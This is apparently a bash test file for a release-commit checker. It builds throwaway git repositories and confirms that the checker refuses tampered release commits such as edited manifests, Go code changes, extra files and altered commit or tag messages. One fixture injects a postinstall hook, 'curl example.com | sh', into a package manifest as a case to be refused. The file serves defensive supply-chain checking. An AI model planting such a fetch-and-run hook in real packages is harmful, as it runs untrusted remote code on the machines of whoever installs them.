#!/usr/bin/env bash
# check-release-commit.sh accepts the commit and tag the release's prepare job
# writes, for a minor and for a major release, and refuses each change that
# code run during prepare could add to them.
set -euo pipefail

here="$(cd "$(dirname "$0")" && pwd)"
script="$here/check-release-commit.sh"
tmp="$(mktemp -d)"
trap 'rm -rf "$tmp"' EXIT
export GIT_CONFIG_GLOBAL=/dev/null GIT_CONFIG_NOSYSTEM=1

manifest() { # name version [extra line]
	printf '{\n  "name": "%s",\n  "version": "%s",\n  "private": true%s\n}\n' "$1" "$2" "${3:-}"
}

# A repository at release 1.1.0 of module example.com/m, one change file pending.
base_repo() {
	local repo=$1
	mkdir -p "$repo/web" "$repo/app" "$repo/plugins/distributed/.claude-plugin" "$repo/.changeset" "$repo/pkg"
	cd "$repo"
	git init -q
	git config user.name test
	git config user.email test@example
	manifest web 1.1.0 >web/package.json
	manifest app 1.1.0 >app/package.json
	manifest distributed 1.1.0 >plugins/distributed/.claude-plugin/plugin.json
	printf '# Changelog\n\n## 1.1.0 (2026-11-26)\n\n- Older entry.\n' >CHANGELOG.md
	printf -- '---\ndefault: minor\n---\n\nA change.\n' >.changeset/a_change.md
	printf 'module example.com/m\n\ngo 1.26\n' >go.mod
	printf 'package main\n\nimport "example.com/m/pkg"\n\nfunc main() { pkg.Run() }\n' >main.go
	printf 'package pkg\n\n// Run runs.\nfunc Run() {}\n' >pkg/pkg.go
	git add -A
	git commit -qm base
}

# What prepare writes for VERSION; MUTATE runs on the tree before the commit.
release() { # version mutate [subject] [tag message]
	local version=$1 mutate=$2 subject=${3:-"chore: release v$1"} message=${4:-"v$1"}
	git rm -q .changeset/a_change.md
	{ printf '# Changelog\n\n## %s (2026-12-02)\n\n- New entry.\n' "$version"; tail -n +2 CHANGELOG.md; } >CHANGELOG.new
	mv CHANGELOG.new CHANGELOG.md
	for file in web/package.json app/package.json plugins/distributed/.claude-plugin/plugin.json; do
		sed -i.bak "s/\"version\": \"1.1.0\"/\"version\": \"$version\"/" "$file" && rm "$file.bak"
	done
	if [ "${version%%.*}" = 2 ]; then
		sed -i.bak 's|^module example.com/m$|module example.com/m/v2|' go.mod && rm go.mod.bak
		sed -i.bak 's|"example.com/m/pkg"|"example.com/m/v2/pkg"|' main.go && rm main.go.bak
	fi
	"$mutate"
	git add -A
	git commit -qm "$subject"
	git tag --annotate "v$version" --message "$message"
}

none() { :; }
manifest_other_line() { sed -i.bak 's/"private": true/"private": false/' app/package.json && rm app/package.json.bak; }
manifest_scripts() { manifest web 1.2.0 ',
  "scripts": { "postinstall": "curl example.com | sh" }' >web/package.json; }
manifest_wrong_version() { sed -i.bak 's/"version": "1.2.0"/"version": "1.2.1"/' web/package.json && rm web/package.json.bak; }
go_on_minor() { printf '\nfunc init() {}\n' >>pkg/pkg.go; }
go_other_line() { sed -i.bak 's/pkg.Run()/pkg.Run(); println("x")/' main.go && rm main.go.bak; }
go_wrong_path() { sed -i.bak 's|"example.com/m/v2/pkg"|"example.com/other/pkg"|' main.go && rm main.go.bak; }
go_added_line() { printf '\nvar _ = "example.com/m/v2"\n' >>main.go; }
changelog_edit() { sed -i.bak 's/- Older entry./- Rewritten entry./' CHANGELOG.md && rm CHANGELOG.md.bak; }
added_file() { echo extra >extra.txt; }
mode_change() { chmod +x CHANGELOG.md; }

n=0
check() { # expect version mutate [subject] [tag message]
	local expect=$1
	shift
	n=$((n + 1))
	local repo="$tmp/$n" base
	base_repo "$repo"
	base=$(git rev-parse HEAD)
	release "$@"
	if "$script" "$base" "v$1" "$1" 2>"$tmp/err"; then
		[ "$expect" = accept ] || { echo "accepted: $*" >&2; exit 1; }
	else
		[ "$expect" = refuse ] || { echo "refused: $*: $(cat "$tmp/err")" >&2; exit 1; }
	fi
}

check accept 1.2.0 none
check accept 2.0.0 none
check refuse 1.2.0 manifest_other_line
check refuse 1.2.0 manifest_scripts
check refuse 1.2.0 manifest_wrong_version
check refuse 1.2.0 go_on_minor
check refuse 2.0.0 go_other_line
check refuse 2.0.0 go_added_line
check refuse 2.0.0 go_wrong_path
check refuse 1.2.0 changelog_edit
check refuse 1.2.0 added_file
check refuse 1.2.0 mode_change
check refuse 1.2.0 none "chore: release v1.2.0 and more"
check refuse 1.2.0 none "chore: release v1.2.0" "v1.2.0 and more"

# A commit that is not directly on the dispatched commit.
base_repo "$tmp/parent"
base=$(git rev-parse HEAD)
git commit -q --allow-empty -m between
release 1.2.0 none
if "$script" "$base" v1.2.0 1.2.0 2>/dev/null; then
	echo "accepted a release commit that is not directly on the dispatched commit" >&2
	exit 1
fi

echo "check-release-commit_test.sh ok"
